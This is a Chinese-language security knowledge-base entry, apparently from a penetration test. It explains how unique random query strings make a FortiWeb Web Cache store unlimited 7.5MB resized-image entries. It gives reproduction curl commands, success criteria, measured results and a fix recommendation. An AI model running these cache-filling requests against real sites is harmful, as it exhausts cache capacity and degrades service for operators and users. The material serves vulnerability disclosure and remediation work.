# FortiWeb Web Cache 唯一 query → 无上限大条目（缓存容量耗尽）

## 一、原理

FortiWeb Web Cache 对 `/media/{hash}/{file}.png?<任意 query>` 的**每个唯一 query 串**都生成一条独立缓存条目，策略取源站响应头（本例 `Cache-Control: public, must-revalidate, max-age=604800` → 缓存 7 天），单条最大 7495276B，且：

- 不需要任何凭据、没有速率限制；
- 缓存命中/未命中只由 `X-Fwb-Webcache` 头体现，无该头=未命中；
- 空 body、404、400 一律不入缓存（阴性对照）。

源站是 ImageSharp.Web 系按需图片处理：一次 `?height=4999` 会把 398x234 / 70KB 的原图重编码成 8503x4999 / 7.5MB（响应放大 107 倍，源站 17~37s CPU）。于是「放大 × 唯一键 × 7 天」三者叠加 = 攻击者用随机参数即可无上限写入 7.5MB 级条目，挤占缓存容量、拉低命中率，并驱逐旧条目（含此前投毒的条目，驱逐后回源重渲染属推断）。

与既有条目的分工：
- kb 1238 = 源站侧 ImageSharp 零鉴权放大（单请求 DoS）；
- kb 1243 = 缓存键归一化不一致导致的内容投毒；
- 本条 = 缓存**层**的条目数量/容量无上限行为与阴性对照。

## 二、前置

1. 目标前置 FortiWeb 且 Web Cache 开启：命中响应带 `X-Fwb-Webcache: <a>:<b>:<c>`，未命中则没有这个头；
2. 源站使用 ImageSharp 式 `/media/<hash>/<file>.png` 按需处理，未启 HMAC，单请求可放大到 MB 级；
3. query 整串进缓存键（换任意无关参数即新键）；
4. 完全匿名，无需 Cookie / Token / siteCode；
5. 本机有系统代理时必须 `curl --noproxy '*'`，否则代理页会伪造 200/长度。

## 三、复现

```bash
B='https://<TARGET>'
M="/media/<hash>/<file>.png"          # 页面 HTML/JS 里真实存在的图
K="n=exhaust$RANDOM"                  # 唯一无关参数，保证是冷键

# 0) 冷键首访问：应为 200 + 数 MB + 数十秒 + 无 X-Fwb
curl -sk --noproxy '*' -D k0.txt -o /dev/null -w '\n%{size_download} %{time_total}\n' "$B$M?height=4999&$K"

# 1) 同 URL 立刻重发：应 200、字节数与 0 完全一致、出现 X-Fwb-Webcache、Cache-Control 剩余 TTL≈604763
curl -sk --noproxy '*' -D k1.txt -o /dev/null -w '\n%{size_download} %{time_total}\n' "$B$M?height=4999&$K"

# 2) 换唯一参数，重复 0-1：每次得到新的 X-Fwb 键与新的 7.5MB 条目（即缓存填充）
curl -sk --noproxy '*' -D - -o /dev/null "$B$M?height=4999&${K}a"
curl -sk --noproxy '*' -D - -o /dev/null "$B$M?height=4999&${K}b"

# 3) 阴性对照：空响应/404 不入缓存（两次均无 X-Fwb）
curl -sk --noproxy '*' -D - -o /dev/null "$B/media/"
curl -sk --noproxy '*' -D - -o /dev/null "$B/media/"
curl -sk --noproxy '*' -D - -o /dev/null "$B/media/<hash>/nope_abc.png"
curl -sk --noproxy '*' -D - -o /dev/null "$B/media/<hash>/nope_abc.png"
```

## 四、判据

成立需同时满足：
1. 步骤 1 出现 `X-Fwb-Webcache`，且 `Content-Length` 与步骤 0 完全一致（证明同一条目命中）；
2. 响应带 `Cache-Control: max-age=...`（剩余 TTL，7 天量级）；
3. 换唯一无关参数能稳定产出新的 X-Fwb 键并再次缓存（证明条目数无上限）。

仅是“第二次变快”不够：字节数不同说明命中的是别的缓存/别的条目。

## 五、影响与边界

- 确认面：每个唯一 query 一份 MB 级条目、TTL 7 天、匿名无限速 → 缓存容量耗尽、命中率下降、旧条目被挤出。
- 推断面：旧条目被驱逐后回源重渲染（实测只看到某旧投毒键失效，未直接观测驱逐）。
- 不要过度声称：应用不会被打挂（源站单次 17~37s CPU，应用层 DoS 见 kb 1238）；也不会省客户端带宽，缓存只省源站。
- 容量估算：条目数 × 单条 ~7.5MB × 7 天保留期。

## 六、失败排查

- 0 字节/代理页 → 缺 `--noproxy '*'`，必要时加 `--http1.1`。
- 步骤 1 无 X-Fwb → 该节点 Web Cache 关闭，或 query 不进缓存键；换节点/换参数名/换图。
- 首访只有几百 KB → 图不适合放大，或参数被 WAF 拦；`height` 超过源站上限会静默回落原图（200 + 原图大小），换小一档。
- 命中后仍耗时数十秒是正常的：命中的是缓存响应，源站成本已由步骤 0 支付。

## 七、修复建议

缓存键只保留白名单内的处理参数（剔掉随机无关参数），或对超大尺寸响应单独设小容量缓存区/更短 TTL，并在缓存前限制单条目大小。

## 八、实测样例

| 请求 | 结果 |
|------|------|
| `?height=4999&n=exhaustA1`（首访） | 200 / 7495276B / 36.803s / 无 X-Fwb |
| 同 URL 重发 | 200 / 7495276B / `Cache-Control: max-age=604763` / `X-Fwb-Webcache: 838583076538872427:78359075914075b89d46bd87a065ea16:94bff2eb787655ebd7e2f0d7219188b4` |
| `?width=100`、`?width=101`、`?width=100&x=1`、`?format=webp`、`?height=4999&n=exhaustA1` | 各自独立 X-Fwb 键，均被缓存（键无归一化） |
| `/media/`、`/media/xyz`、`/media/<hash>/nope_abc.png`（各两次） | 200 + `Content-Length: 0`，两次均无 X-Fwb（不入缓存） |
| 路径 `%00` → 400（nginx, no-store）；双编码路径 → 404 CL:0 | 均不缓存 |